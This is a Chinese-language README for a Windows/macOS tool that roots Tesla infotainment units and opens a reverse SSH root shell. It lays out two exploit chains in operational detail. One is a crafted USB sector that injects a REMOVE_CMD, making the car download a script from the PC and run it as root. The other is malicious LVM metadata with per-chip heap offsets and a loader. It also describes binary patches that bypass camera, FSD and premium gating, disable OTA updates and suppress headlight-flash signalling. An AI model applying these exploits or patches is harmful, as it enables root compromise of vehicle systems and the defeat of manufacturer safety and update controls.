<div align="center">

# Tesla Root SSH

**特斯拉车机一键 Root + SSH 通道 —— Windows / macOS 双平台**

利用车机 udev 的 `REMOVE_CMD` 触发链：特制 U 盘 → 拔盘触发 → 车机从本机 `HTTP:8000` 下载并执行脚本 → 建立反向 SSH 隧道 → 本机拿到 root shell。
**2026.26.300.12 车机**走另一条 LVM 触发链（`B_66030` 恶意 PV 元数据 → LBA0 加载器 → LBA 131072 代理：SSH 反连或免网络的扇区邮箱），同样建立反向 SSH 隧道；两条链并行、互斥，界面里各自一个按钮。

Windows 版（C# / .NET 10 WinForms）与 macOS 版（SwiftUI）功能与中文文案 1:1 对应，**卡密 / 联网激活已完全移除**。

已合并上游 [tesla-rootssh](https://github.com/SZK01010101010101/tesla-rootssh) **v1.1.10（提交 `78169bf`）**：fsd-cn 完整适配（SR 方案 A + 阶段 1/2 + 路口鸟瞰尾桩）、300.12 Atom/ESP32-S3/扇区邮箱与「200.11 及以下 REMOVE_CMD / 300.12 LVM」选路、AMD 300.12 EAP 重启循环规避、mac 写盘几何三路回退；同时保留本地独有的自定义恢复、静态全屏 UI 组、开机自动重挂等。

</div>

---

## 目录

- [它做什么](#它做什么)
- [原理](#原理)
- [双平台对照](#双平台对照)
- [仓库结构](#仓库结构)
- [快速开始](#快速开始)
- [七个页面](#七个页面)
- [从源码构建](#从源码构建)
- [实现细节与已知坑](#实现细节与已知坑)
- [常见问题](#常见问题)
- [免责声明](#免责声明)

---

## 它做什么

车机固件里有一段 udev 规则，会读取 U 盘末尾扇区的内容，把其中的 `E:xxx=yyy` 解析成环境变量，并在拔盘时以 root 执行 `REMOVE_CMD`。本项目就是这条链路的完整实现：

1. 往 U 盘**末尾第 N-2 扇区**写 512 字节（**不保证保留盘上原有文件**：若该区间落在分区/文件系统内，会覆盖文件内容或分区元数据；无法证明空闲时默认拒绝，仅明确确认使用已备份的专用空盘才继续；目标盘必须带可靠 UUID/序列号强介质标识）
2. U 盘插到车机 USB 口，等 3~5 秒拔出
3. 车机以 root 执行触发命令：先下载到 `/home/tesla/fixip.new`，chmod + `mv` 覆盖为 `/home/tesla/fixip.sh` 成功后才执行（下载失败不会执行残留旧脚本）
4. `fixip.sh` 装好一个独立 sshd（:2222）和一个 `revwatch.sh` 守护进程
5. `revwatch.sh` 用 `ssh -R` 把车机 `127.0.0.1:2222` 反向映射到电脑的 `127.0.0.1:2200`
6. 电脑 `ssh -i id_tesla -p 2200 root@127.0.0.1` → 车机 root shell

隧道建立后，图形界面提供**配置开关表**（读车机 `ldvs` 配置、改值、回读校验）、**自定义命令**、**文件管理**（浏览 / 编辑 / 上传 / 下载，保存前自动 `.bak`）、**AI 帮改**（本地关键词筛选，手动确认改动）、**车机补丁**（哨兵回放 / 库补丁组 / SR 显示增强）、**车辆模型 / 全屏 UI**（集成 MCU2-Model-Manager，安装/启动/注册/全屏开关）。

---

## 原理

```
        PC (Windows / macOS)                        Tesla 车机 (Linux)
 ─────────────────────────────                 ──────────────────────────────
  agent_server.py   :8000   ────── HTTP ──────▶  curl 拉 fixip.sh / a.sh
                                                 fixip.sh: 装 sshd:2222 + revwatch

  rev_ssh_server.py :2222   ◀── 反向 SSH ──────  revwatch: ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
                                                 (车机用自己的 sshd 监听 2222)

  PC 127.0.0.1:2200 ──隧道──▶ 车机 127.0.0.1:2222  =  root shell
```

- **车机 → PC:2222**：用户固定为 `rev`，用 `id_rev` 私钥认证；服务端只放行转发到 `127.0.0.1/localhost/::1` 的 `{2200, 2201}` 端口
- **PC → `root@127.0.0.1:2200`**：用 `id_tesla` 私钥，得到车机 root shell
- **U 盘载荷格式**：`"Intel Raid ISM Cfg Sig. "` + `\nE:REMOVE_CMD=<命令>\n`，补零到 512 字节；写入 LBA = `总扇区数 - 2`
- **触发命令**：`/bin/sh -c 'for H in <PC_IP>; do curl -fsS -m 3 -o /home/tesla/fixip.new http://$H:8000/fixip.sh && chmod 755 /home/tesla/fixip.new && mv /home/tesla/fixip.new /home/tesla/fixip.sh && sh /home/tesla/fixip.sh && exit; done'`（约 230 字节，远低于 474 字节上限；只有在下载、chmod、mv 都成功后才执行，避免执行车机上残留的旧 `fixip.sh`）

`/home` 分区重启后保留，所以**落地过一次之后，后续重连不再需要写盘** —— 直接点「只启动 SSH 通道」即可。

### 先选路：200.11 及以下 → REMOVE_CMD 盘；300.12 → LVM 触发盘

同一支 U 盘**只能二选一**：`blkid` 对整盘只给一个 `ID_FS_TYPE`。200.11 链要 `isw_raid_member`（末扇区 `Intel Raid ISM Cfg Sig.`），300.12 链要 `LVM2_member`（LBA0 的 `LABELONE`）——`idinfos[]` 里 isw 探针排在 lvm2 前面，同时命中就整盘判成 `isw_raid_member`，`69-dm-lvm.rules` 的 `ENV{ID_FS_TYPE}!="LVM2_member", GOTO="lvm_end"` 直接把 pvscan 挡掉。所以：

| 车机固件 | 用哪个盘 | 写盘方式 |
|---|---|---|
| 2026.26.200.11 及以下（`uname -a` 里的 hostname 是 `infoz`，AMD 车机） | 「2. 200.11 及以下车机 · REMOVE_CMD 盘」+「一键制作 U 盘并启动 SSH」 | **只写末扇区**（LBA 总扇区数 − 2），不清空 U 盘里的文件 |
| 2026.26.300.12（`uname -a` 的 hostname 是 `ice`、内核 `5.4.302-PLK`，Atom / AMD 都有） | 「2b. 300.12 车机 · LVM 触发盘」 | **整盘写 128 MiB**，会清空该 U 盘（专用盘） |

固件判据（车机端）：`cat /usr/lib/udev/rules.d/50-udev-default.rules | wc -l` → **117 行含 `REMOVE_CMD` hook = 200.11 及以下，115 行 = 300.12**（300.12 删了 `ACTION=="remove", ENV{REMOVE_CMD}!="", RUN+="$env{REMOVE_CMD}"` 那条）。`uname -a` 主机名：`infoz` = AMD；`ice` + `Linux ice 5.4.302-PLK` + `Intel(R) Atom(TM) Processor A3950 @ 1.60GHz` = Atom（Intel MCU2）。

### 300.12 车机：LVM 触发链（AMD / Atom）

2026.26.300.12 上 `REMOVE_CMD` 这条路走不通了，改走 **LVM PV 元数据**（`B_66030`）触发：

```
        PC (Windows / macOS)                        Tesla 车机 300.12 (LVM)
 ─────────────────────────────                 ──────────────────────────────
  U 盘（整盘 128 MiB 镜像） ──── USB ─────────▶  udev → lvm pvscan 读 LBA0 的恶意 PV 元数据
                                                  → 执行 LBA0 的 /bin/sh 加载器
                                                  → dd skip=131072 count=16 | setsid /bin/sh
                                                  → LBA 131072 的 root 代理：
                                                     装 sshd:2222 + revwatch（id_rev 反连 PC:2222）
                                                     + 从 HTTP:8000 拉 fixip.sh
  rev_ssh_server.py :2222   ◀── 反向 SSH ──────  ssh -R 127.0.0.1:2200:127.0.0.1:2222 rev@PC
  PC 127.0.0.1:2200 ──隧道──▶ 车机 127.0.0.1:2222  =  root shell
```

- **镜像布局**（128 MiB / 262144 × 512B）：LBA 0..20 = `B_66030_blob.bin`（LBA0 加载器 + LVM2 元数据），LBA 131072..131084 = `ssh_agent.sh`（≤ 8192 字节，`REV_HOSTS`/`REV_PORT` 由生成器替换），其余全零
- **`REV_HOSTS` 写死在镜像里**：生成镜像时把当前选中的网卡 IP 填进去，换 Wi-Fi / 换 IP 要重做整盘
- **整盘写入会清空 U 盘**（≥ 128 MiB 的专用盘），和 `REMOVE_CMD` 的「只写末 512 字节」不同 —— 界面里是另一个按钮，写前会弹确认
- 车机侧装的东西和 200.x 完全一致：`sshd :2222`（`id_tesla` 公钥）+ `revwatch`（`id_rev` 反连）+ `curl` 拉 `/home/tesla/fixip.sh`，所以隧道建立后的配置/命令/文件/AI/补丁各页照常用
- 产物：`mac/lvm/B_66030_blob.bin`（sha256 `2c04da17…`）+ `mac/lvm/ssh_agent.sh`（模板，含 cgroup 迁移块 + fixip 拉取块）+ `mac/lvm/sector_agent.sh`（扇区邮箱脚本，1777 B）

#### 300.12 的两种盘面：SSH 反连 vs 扇区邮箱

LBA 0..20 的 blob 一样，**只有 LBA 131072 的代理不同**（`--agent ssh|sector`，界面 2b 区「代理」下拉）：

| `--agent` | LBA 131072 | 通知机制 | 需要电脑起服务 | 用途 |
|---|---|---|---|---|
| `ssh`（默认） | `ssh_agent.sh`（≤ 8192 B） | 装 `sshd:2222` + `revwatch` 反连 `PC:2222` | 要（HTTP 8000 + 反向 SSH 2222） | 拿到 root shell，之后配置/命令/文件/AI/补丁全套 |
| `sector` | `sector_agent.sh`（1777 B） | **扇区邮箱**：每 1 秒读 LBA 131200 的 `<id>\n<命令>` 执行，输出写 LBA 131264（32 扇区 / 16 KiB），状态写 LBA 131328 | **不要**（不联网、不装东西） | 真车验证 / 只读命令 / 预埋命令带结果回读 |
| `sector` + `--trigger` | 同上，LBA 131200 预埋「拉 fixip.sh 的 curl 循环」 | 同上 | 要（拉 fixip.sh 后走 ssh 链） | 无网探测确认后直接落地 |

扇区邮箱的常量（`lvm_usb.py`）：`CMD_LBA=131200`、`OUT_LBA=131264`（`OUT_SECTORS=32`）、`STAT_LBA=131328`、`RAN_MARK_LBA=131329`（`L`）、调试标志 `131400/131408/131416/131424/131432/131440/131448`（`X A 1 2 3 4 5`）。

**Atom + `--agent sector` + 默认命令 `id; uname -a` 的镜像就是交接包真车验证过的那个盘**：sha256 `f699e1e53feee2485cab3c51e29decd8df52e02e3d9abf17a56ded08a7ae0355`（`tests/test_lvm_chip.py::TestSectorMailbox` 逐字节锁住）。真车环境：`Linux ice 5.4.302-PLK`、`Intel(R) Atom(TM) Processor A3950 @ 1.60GHz`、glibc 2.41、中国区 `2026.26.300.12`，输出区回写 `uid=0(root)`。**纯 U 盘，不需要 ESP32。**

扇区邮箱模式的判读（`--inspect` / 界面「LVM 盘检查」）：`agent_mode=sector`、`ran`（131329 首字节 `0x4C`）、`cmd`（131200 的预埋命令）、`status`（131328，`<id> <rc>`）、`out`（131264 的输出）、`flags`（7 个调试标志）、`root_confirmed`（输出区含 `uid=0(root)`）。改命令要换 id（agent 内存里记着上次的 `last`）：`lvm_usb.py --send-cmd "id" /dev/diskN`（自动取旧 id + 1）。

#### 两套芯片：AMD（Ryzen）与 Atom（Intel MCU2）

300.12 的 `lvm2` 是同一个 2.03.31，但 AMD 与 Atom（Intel MCU2）的 rootfs 是**两份不同编译产物**，`cmd_context` 的堆偏移不重合。恶意 PV 元数据里 `testlv` 的 `stripes` 数组有 4 个特殊 extent 值就是「受控数据」（越界写进 `cmd_context` 一带）：

| 槽位 | AMD（`B_66030`） | Atom（Intel MCU2，**真车验证**） |
|---|---|---|
| pe49 | 417287 = 0x65e07 | **433687 = 0x69e17**（= 0x69c77 + 0x1a0） |
| pe55 | 268362996 | 268362996 |
| pe59 | 268132868 | 268132868 |
| pe61 | 266562673 | **266586921 = 0xfe3cb29** |

`cmd->filter` 偏移 F = `pe49 + 0x229`：AMD = **0x66030**（417287 + 0x229），Atom = **0x6a040**（433687 + 0x229）。早期笔记/静态分析报告里写的「F − 0x230」是笔误（0x66030 − 0x230 = 0x65e00 ≠ 0x65e07），真车验证的是 +0x229。Atom 的 pe61 比 AMD 大 24248（不是 16 的倍数），**是独立自由度**——不能用 AMD 调出来的 (F, A/B shift) 两轴模型外推 Atom。`pe55 / pe59` 与 AMD 相同。Atom blob sha256 `5ea143f9…`，由 `retune_blob` 在 AMD 原厂 blob 上原地改 4 个数 + 重算两处 CRC 得到。

界面 2b 区有「车机芯片」下拉（AMD / Atom）与「代理」下拉（SSH 反连 / 扇区邮箱 / 扇区邮箱 + 触发命令），`lvm_usb.py --build --chip atom` 会在 AMD 原厂 blob 上**原地改这 4 个数字并重算 LVM2 的两处 CRC**（`mda_header` 自身 + `raw_locn[0]`），不另存 blob 文件；AMD 原厂 blob 一字节不动。选错芯片的表现是：`pvscan` 读完元数据就退出（不执行 LBA0 加载器），车机没有任何反应也不报错。`--inspect` 会按 blob 的 sha256 回显识别出的芯片（`chip: amd|atom`）。

---

## 双平台对照

| 方面 | Windows 版 | macOS 版 |
|---|---|---|
| 界面 | C# / .NET 10 WinForms | SwiftUI（单文件 `main.swift`） |
| 后端 | 内嵌 Windows Python 3.13（`scripts/runtime/`）+ asyncssh | 系统 `/usr/bin/python3` + `_vendor/asyncssh` |
| 造盘 | `\\.\PhysicalDriveN` + WMI 枚举 | `/dev/rdiskN` + `diskutil` |
| 提权 | `app.manifest` asInvoker，写盘时提示右键「以管理员身份运行」（UAC） | `sudo` 运行写盘命令 |
| 防火墙 | `netsh advfirewall` | 首次监听系统弹窗「允许来电连接」 |
| 业务脚本 | `agent_server.py` / `rev_ssh_server.py` / `fixip.template.sh` / `a.sh` / 密钥 —— **与原版逐字节一致** | 同上，同一份文件 |
| 卡密验证 | 原版 `trs-activate.pages.dev` + 绑机 —— **已移除** | 同，已移除 |
| 启动页调试 | 环境变量 `TRS_PAGE=1..7` | 环境变量 `ROOTSSH_PAGE=home/config/cmd/files/ai/mcu/model` |
| 崩溃日志 | `%APPDATA%\TeslaRootSSH\crash.log` | `~/Library/Application Support/TeslaRootSSH/` |

`car_config.py` 是唯一有平台差异的业务脚本：Windows 分支把备份写到 `%APPDATA%\TeslaRootSSH\backups` 并强制 stdout 为 UTF-8（见[已知坑](#实现细节与已知坑)）。

---

## 仓库结构

```
tesla-rootssh/
├── win/                      Windows 版（.NET 10 WinForms）
│   ├── *.cs                  界面 + 业务（Page*.cs 对应七个页签）
│   ├── TeslaRootSSH.csproj
│   ├── app.manifest
│   ├── catalog.tsv           车机配置项候选表（320 项）
│   └── scripts/              Python 后端（内嵌 runtime/ 不进仓库）
│       ├── agent_server.py   HTTP :8000
│       ├── rev_ssh_server.py 反向 SSH :2222
│       ├── car_config.py     配置读写 / dump / export
│       ├── model_manager.py  MCU2-Model-Manager 安装/启停/全屏 UI
│       ├── fixip.template.sh 车机脚本模板
│       ├── a.sh              车机常驻 agent（可选）
│       ├── mcu2/             随包分发的 MCU2-Model-Manager v0.2.0 + mcu2ctl
│       └── ssh/              密钥对
├── mac/                      macOS 版（SwiftUI）
│   ├── app/RootSSH/main.swift
│   ├── app/RootSSH/Info.plist
│   ├── build.sh              一键编译 + 打包 + ad-hoc 签名
│   ├── run.sh                启动 / 停止 8000 + 2222
│   ├── make_usb.py           造盘（写盘 / 生成镜像 / 检查 / 恢复）
│   ├── usbdisk.py            纯 Python 造 MBR + FAT32 镜像
│   ├── lvm_usb.py            300.12 LVM 触发盘（--build / --inspect / --device）
│   ├── lvm/
│   │   ├── B_66030_blob.bin  恶意 PV 元数据 + LBA0 加载器（10752 B）
│   │   ├── ssh_agent.sh      LBA 131072 root 代理模板（__ REV_HOSTS / REV_PORT）
│   │   └── sector_agent.sh   LBA 131072 扇区邮箱代理（1777 B，= esp32 sketch 里的 AGENT_SCRIPT）
│   ├── netinfo.py            探测本机私有 IP / MAC
│   ├── make_fixip.py         用本机 IP 填 fixip.template.sh
│   ├── connect.sh            连车机 root shell
│   ├── model_manager.py      ⑦ 车辆模型 / 全屏 UI 后端
│   ├── mcu2/                 上游 Release 包 + 静态全屏辅助程序
│   └── ssh/
├── docs/
│   └── 安卓移植可行性.md       Android 端移植可行性调研（含 libaums / MINA SSHD 源码核对）
├── esp32/                    ESP32-S3 无线 U 盘 gadget（诊断 + 免插盘，见 esp32/README.md）
│   └── lvm_gadget/
│       ├── lvm_gadget.ino    Arduino sketch（USB MSC + Wi-Fi AP + HTTP 遥测）
│       ├── usb_blob_amd.h    AMD blob 头（lvm_usb.py --emit-esp32-headers 生成）
│       └── usb_blob_atom.h   Atom blob 头（同上）
└── assets/
```

---

## 快速开始

### Windows

1. 下载 Release 里的 `TeslaRootSSH-win-x64.zip`，解压到任意目录（**不要只拷 exe，要整个目录**，`scripts/` 必须一起在）
2. 右键 `TeslaRootSSH.exe` →「以管理员身份运行」（写 U 盘需要）
3. ①页选好网卡（显示 PC 的 IP / MAC）→ 选好 U 盘 → 点「一键制作 U 盘并启动 SSH」（200.x 及以下固件）
   **300.12 固件**：选好 U 盘 → 点 2b 区的「制作 300.12 LVM 触发盘（整盘写）」（会清空该 U 盘）
4. 把 U 盘插到车机 USB 口，等 3~5 秒（300.12 等 5~10 秒）拔出（扇区邮箱盘：插 10 秒后拔回电脑，点「LVM 盘检查」看输出区）
5. 状态栏出现「车机隧道 2200：已连通」后，点「进入 Root SSH」

### macOS

```sh
# 1) 启动服务（会先生成 fixip.sh，再起 8000 / 2222）
cd mac
python3 -m venv .venv && .venv/bin/pip install asyncssh
./run.sh

# 2) 制作并写入 U 盘（仅用带合法 UUID、非 GPT/MBR 有效布局的专用空盘；
#    GPT 元数据区域禁止写入；无法证明目标空闲时默认拒绝，确认专用盘后加 --force-dedicated；
#    该盘已有原始备份时默认拒绝；覆盖需先用 --overwrite-backup 取得当时的状态/候选标识，
#    再以 --overwrite-backup --overwrite-candidate TOKEN --overwrite-state STATE 二次确认：
#    新备份保存本次操作前盘面，旧备份归档为 .old 且不参与自动恢复；布局变化/候选变化/目录无法核实要求重新核对）
#    /dev/rdiskN 与 /dev/diskN 别名均可，脚本会归一为同一整盘核对唯一性（按规范化 UUID 排重）
#    多网卡时建议用 --ips 只指定「车机同网段的那台 PC 的 IP」
sudo .venv/bin/python make_usb.py --device /dev/rdiskN --yes --ips "192.168.x.y"

# 3) U 盘插车机 USB 口，等 3~5 秒拔出，隧道自动建立

# 4) 连接 root shell
./connect.sh

# 恢复原扇区（自动恢复与显式 --bak 均只接受强身份/布局/摘要匹配的当前版本 v6；旧版 v2/v3/v4/v5 及裸 .bak 不兼容，
# 发现旧版文件时列出路径（不删除不改写），请保留旧件并人工核对；重新制作只能备份当前盘面、无法找回历史内容；
# 自动恢复找不到或找到多份匹配时提示「无法自动确定备份，请人工核对」，不按时间/随机数/内容猜测；
# 显式 --bak 同样只接受当前 v6 且校验强身份/摘要/布局；必须 --yes；已是原文不写；失败退出码为 1）
# sudo .venv/bin/python make_usb.py --restore /dev/rdiskN --yes
# sudo .venv/bin/python make_usb.py --restore /dev/rdiskN --bak /path/to/backup.bak --yes

# 停止
./run.sh stop
```

也可以直接下载 Release 里的 `Tesla-Root-SSH.dmg`，拖进「应用程序」后打开（已 ad-hoc 签名，首次打开需在「系统设置 → 隐私与安全性」点「仍要打开」）。

只生成镜像不写盘，先看效果：

```sh
.venv/bin/python make_usb.py --image tesla_trigger.img --size-mb 64
.venv/bin/python make_usb.py --hex          # 只看 512 字节载荷扇区

# 300.12：只生成 128 MiB LVM 镜像（写到 ~/Library/Application Support/TeslaRootSSH/lvm_B_66030_usb.img）
.venv/bin/python lvm_usb.py --build --ips "192.168.x.y"
# Atom（Intel MCU2）车机：加 --chip atom（只换元数据 pe 调参，其余一样）
.venv/bin/python lvm_usb.py --build --ips "192.168.x.y" --chip atom
# 整盘写入 U 盘（会清空；需 root；--yes 确认）
sudo .venv/bin/python lvm_usb.py --device /dev/rdiskN --ips "192.168.x.y" --yes
# 300.12 扇区邮箱盘（免网络；Atom + 默认命令 == 交接包真车验证镜像 f699e1e5…）
.venv/bin/python lvm_usb.py --build --chip atom --agent sector --out atom_mailbox.img
# 邮箱盘上再预埋一条命令（id 自动 +1；改命令必须换 id）→ 插车 10 秒 → 拔回来看
sudo .venv/bin/python lvm_usb.py --send-cmd "id; uname -a" /dev/rdiskN
# 只读检查该盘是不是 300.12 LVM 触发盘（blob / 代理类型 / REV_HOSTS / chip / 邮箱输出区）
.venv/bin/python lvm_usb.py --inspect /dev/diskN
```

---

## 七个页面

| 页签 | 作用 |
|---|---|
| **① U 盘 / SSH 通道** | 选网卡（读 IP / MAC）、选择专用 U 盘（初始不选盘，排除系统盘/不适用介质，显示目标 LBA）、写入/恢复前明确确认、一键制作、只启动 SSH、进入 Root SSH、扇区检查、按介质标识校验后恢复 U 盘原扇区、实时状态与日志；**2b 区**：300.12 LVM 触发盘（整盘 128 MiB、会清空 U 盘）+ LVM 盘检查 |
| **② 车机配置开关** | 隧道连通时用 `car_config.py --dump` 读车机真实当前值，否则回落到 `catalog.tsv`；勾选改值后写入并**回读校验**，支持「还原初始」「导出 CSV」 |
| **③ 自定义命令** | 单行 Linux 命令通过 SSH 在车机执行，输出/报错实时显示，支持历史（↑↓）、停止、清屏 |
| **④ 文件管理** | `ls -la` 浏览、编辑保存（自动生成 `.bak`）、还原 `.bak`、上传 / 下载（scp 走 :2200） |
| **⑤ AI 帮改** | 关键词在本地匹配，仅列出已备份的可改开关。确认前请逐项检查目标值 |
| **⑥ 车机补丁** | 都是「改车机自带二进制 / 库 → bind-mount 覆盖 → 重启服务」，不改 `/usr` 原件，车机重启后失效需重跑。**A 哨兵回放**：按**符号名**定位 `QtCarServer` 的 `hasMobileDashcamViewer / mobileDashcamViewerEnabled / hasWebcamFeature`（不再写死偏移）+ `libQtCarGUI` 三处（CN 跳转改 jmp、入口恒 true、`WebcamSwitch::updateSwitch` 去 premium 门控），建远程录像标志文件，并做**实时哨兵**（`hermes-livestream` 去 factory 门控 + `GUI_mobileCameraAccessEnabled=true`）；另有独立按钮**能力全放开**（参考 ZZctines/tesla-infoz-webcam-unlock）：对 `QtCarServer / libQtCarGUI / libQtCarVAPI` 三库按符号名把 10 个 `VehicleUtils` 摄像头能力函数（Capabilities / Feature / MobileDashcam / Summon / Selfie / SentryPreviews / CabinCamera / Photobooth）入口打成 `b001c39090` 恒 true + GUI 的 `WebCamSettings::isAvailable`，另建 `remote_photobooth_enabled`；**不闪灯**（独立按钮）：按符号名定位 `WebcamCommandHandler::headlightTimerTick()`，入口 3 字节换 `31 c0 c3`（`xor eax,eax; ret`，原厂 `41 57 41` 整段替换才栈平衡）—— 这个 tick 在摄像头会话激活期间把 `GUI_headLightFlashRequest` 写成 1，短路后开实时摄像头大灯不再闪；视频 / 音频 / WebRTC 与接近灯、回家照明、远光、转向灯全不动，跟 A 区共用 `/tmp/QtCarServer.patched` 副本，A 区重跑时会自动补回这 3 字节；**B 库补丁组**：`vent`（副驾出风 / 欢迎动画）、`theater`（剧场 / 全挡视频 / 挡内全屏 / Boombox）、`drivemodes`（加速模式 / 牵引力 / TLSSC / 自动换挡 / AP 限速 / USS 十区）、`otahide`（关闭 OTA / 屏蔽更新弹窗）、`summon`（智能召唤 1000m / 配置变化不重启）、`fsd`（FSD 控制权 / 全能力放开 24 处）、`noelon`（17 个服务桩 + odin 远程执行面封堵）；**C SR 显示增强**：`libApVizGodot` 18 处 dd 补丁 + 注入 lane_smooth 代码页 + `ap_visualization.zip` shader / 配色改写；**D EAP 无模块**（sdv 开关法）：`VAPI_autopilot=Enhanced(2)` + 一组 EAP `FEATURE_*` 开关 + 每 5 秒 keepalive + `/home/tesla/fixip.sh` 开机自启，不碰证书 / `.so` / FSD 专属开关；**E 车机重启后一键恢复**：每次启用都记进 `/home/tesla/.trs_state.json`（`/home` 重启保留），重启后照单重放 |
| **⑦ 车辆模型 / 全屏** | 集成 **MCU2-Model-Manager v0.2.0**（仅 Model 3 Intel MCU2，已验证中国区 2026.26.200.11 / 2025.45.32.1）。安装/更新随包的上游 Release、启动/停止车辆模型进程、注册应用栏图标、恢复原厂 3D 模型；**全屏 UI** 通过 `mcu2ctl` 按 `libQtCarGUI` 符号与代码特征定位后修改 `QtCar` 运行态开关（不写文件、不重启 QtCar）；`2026.26` 自动展开，`2025.45` 需手拖左侧栏。模型浏览、下载、360° 预览、切换和自定义 GitHub/GitLab 订阅仍在车机「车辆模型」App 内操作 |

`catalog.tsv` 格式：`键名 \t 类型 \t 模块 \t 中文说明 \t 默认值 \t ...`（320 项，可自行扩充）。

### ⑦ 车辆模型 / 全屏 UI 使用说明

- 仅支持 **Tesla Model 3 · Intel MCU2（Atom A3950）**；AMD 车机、其他车型/固件不适用。需要先完成 ① 页 U 盘 Root 并保持 SSH 隧道连通。
- 首次顺序：**安装 / 更新 v0.2.0 → 启动应用 → 注册到应用栏**。`register.sh` 会重启 QtCar，中控屏黑约 10 秒，必须驻车 P 挡操作；之后在车机应用栏打开「车辆模型」，模型下载/预览/切换/自定义仓库都在该 App 内完成。
- 全屏开关会先暂停车辆模型进程（若正在运行），运行 `mcu2ctl fullscreen on/off` 并同步 `state.json`，再恢复该进程。`mcu2ctl` 是随包分发的静态 x86-64 Linux 程序，源码与测试在 `assets/mcu2/mcu2ctl-src/`；按符号名和机器码特征识别 2026.26 / 2025.45 两种全屏开关，不支持其他版本时不写入并提示。
- 模型切换与“恢复原厂模型”由上游 App / `mcu2ctl` 使用 `mount --bind` 覆盖 `/usr/tesla/UI/assets/ap_visualization.zip` 并重启 `apviz`；不改写 `/usr` 原件，车机重启后恢复原厂。异常时上游 App 自动回退；模型包可能带 Godot 脚本，只订阅可信仓库。
- 车机重启后 Root 隧道、车辆模型进程和应用栏图标都会复位；重新 Root 后在本页依次点「启动应用」「注册到应用栏」。已下载模型、订阅仓库和设置保留。切全屏前会短暂重启车辆模型进程，是正常行为。
- 随包资产的来源、版本、SHA-256 和 GPL-3.0 许可见 `assets/mcu2/` 与 `mac/mcu2/LICENSE-MCU2-Model-Manager.txt`；上游项目：<https://github.com/DooperJ/MCU2-Model-Manager>。

---

## 从源码构建

### Windows

需要 .NET SDK 10（或在 macOS / Linux 上交叉编译需加 `-p:EnableWindowsTargeting=true`）。

```powershell
dotnet publish -c Release -r win-x64 -p:EnableWindowsTargeting=true
# 产物：bin\Release\net10.0-windows\win-x64\publish\
```

`scripts/runtime/`（内嵌 Python 3.13 + asyncssh）不进版本库，需自行准备：把便携版 Python 放进 `scripts/runtime/`，保证 `runtime/python.exe` 存在。没有内嵌 runtime 时会回落到系统 `python`。

⑥ 页 A 区的「定位偏移」用 `qtcarserver.py` 反汇编 `QtCarServer` 重新算补丁偏移，需要 `capstone` + `pyelftools`：

```powershell
scripts\runtime\python.exe -m pip install capstone pyelftools
```

没装也能用——三处偏移会回落到内置表（仅适用固件 `2026.26.200.11`），但换固件后必须装依赖重新定位。

A 区的 GUI 守卫（`libQtCarGUI.so.1.0.0` 的三处）**不写死偏移**：车机上按 ELF 动态符号表（`.dynstr` → `.dynsym` → `st_value` 经 `PT_LOAD` 换算文件偏移）找 `VehicleUtils::hasMobileDashcamViewer` / `mobileDashcamViewerEnabled` / `WebcamSwitch::updateSwitch`，所以换固件也能自己定位；改法同上游 [Tesla-USB-Root](https://github.com/Kaiser-DMr/Tesla-USB-Root) `docs/remote-camera-p12-r211.md` 与 [tesla-cn-live-camera-mod](https://github.com/981773252/tesla-cn-live-camera-mod)：`hasMobileDashcamViewer` 里 `cmp ebp,0x434e` 后面的 `jne 0x27` 改 `eb 0x27`（取消 CN 排除、保留非 CN 分支），`mobileDashcamViewerEnabled` 入口 6 字节改 `b8 01 00 00 00 c3`（恒 true），`WebcamSwitch::updateSwitch` 里 `call …; test al,al; je` 的那条 `je` 抹成 `90 90`（无 premium 时不再禁用实时画面开关）。改完的库与 B 区库补丁组**共用同一份 `/home/tesla/car-menu/libGUI.patch` 副本**，偏移/原字节记在同目录 `gui_guard.json`（三处；旧版只记 has/en 两处的记录会只补定位 WebcamSwitch 并升成三处）；两边谁先回滚都会检查对方是否还在用这份副本，只有都不用了才 `umount` + 删副本。

**车机 `/bin/grep` 是 busybox，没有 `-b`。** 所以在车机上定位符号不能 `grep -aboF` 拿字节偏移。`mcu_mod.py` 的 `_sym_stname()` 顺序是：① 只有确认是 GNU grep 才用 `/usr/bin/grep -a -b -o -F`（`--version` 里含 GNU；车机 PATH 里 `/bin/grep` 会先命中 busybox，且 `/bin/grep` 与 `/usr/bin/grep` 是两个不同实体）；② 车机 busybox `strings -t d -n <len>` 在 `.dynstr` 切片里按名字精确匹配；③ 最后兜底 `od -An -v -tx1` 全段 hex + `awk index`。三条都只依赖车机自带命令。

**QtCarServer 的 `hasWebcamFeature` 也按符号动态定位**（`_gui_locate([("webcam", SYM_BIN_WEBCAM)], path=BINPATH)`）：在 QtCarServer 的 `.dynsym` 里找 `_ZN12VehicleUtils16hasWebcamFeatureEv`，入口 6 字节改 `b801000000c3`（上报 `VehicleConfig.webcam_supported` / `VehicleState.webcam_available` = true）。找不到只记一条警告，不挡主流程。

**实时哨兵（Live Camera）**：`mcu_mod.py --live` 做两件事 —— ① `/etc/sv/hermes-livestream/run` 里 `if /usr/bin/is-factory-gated 2>/dev/null; then sv once hermes-livestream; exit 0; fi` 整段 awk 去掉（原件备份 `/tmp/hl_run.orig`，改后 `/tmp/hl_run.patched` 校验无 `is-factory-gated` 且还有 `RunSandbox`），bind-mount 覆盖 run、`sv up hermes-livestream`；② `sdv GUI_mobileCameraAccessEnabled true`（带 10 次重试并用 `lv` 回读确认 `true`）。`--apply` 会顺带做这两步；`--live-revert` 单独还原（`sv down` → 卸挂载 → 删副本 → `sdv … false`）。手机端还要 LSPosed 模块 + `patched.bundle`，并开启哨兵模式（见参考仓库 `phone/LSPosedTeslaBundleHook`）。

**回滚卸载必须「先停服务、再逐层卸、失败 `umount -l` 兜底」。** 原来 `revert()` 只 `umount` 一次且没停服务：qtcar / qtcar-carserver 还映射着被覆盖的库/二进制 → `umount` 报 EBUSY，残层就留在 `/proc/mounts` 里，用户得反复点回滚才能卸掉一层。现在统一走 `_umount_all(target)`：循环最多 8 轮，每轮先数 `/proc/mounts` 里该目标有几层，`umount` 失败就 `umount -l` + `sleep 1` 重试，最后回报 `left=N`；调用方（`revert()` / `revert_gui()` / `revert_live()` / `car_patch.revert_lib()`）都先 `sv stop` 对应服务。`apply` 前也会先卸掉旧层，避免叠第二层。

